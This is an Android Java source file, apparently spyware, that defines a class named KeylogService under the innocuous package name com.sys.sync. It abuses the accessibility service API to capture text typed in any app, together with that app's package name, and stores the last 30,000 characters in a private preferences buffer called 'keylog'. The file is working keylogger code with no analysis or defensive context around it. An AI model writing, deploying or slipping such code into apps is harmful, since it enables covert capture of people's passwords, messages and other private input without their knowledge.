package com.sys.sync;
import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;
public class KeylogService extends AccessibilityService {
    @Override public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            CharSequence t = e.getText().isEmpty() ? null : e.getText().get(0);
            if (t != null) {
                android.content.SharedPreferences sp = getSharedPreferences("keylog", MODE_PRIVATE);
                String c = sp.getString("buf", "") + e.getPackageName() + ": " + t + "\n";
                if (c.length() > 30000) c = c.substring(c.length() - 30000);
                sp.edit().putString("buf", c).apply();
            }
        }
    }
    @Override public void onInterrupt() {}
}
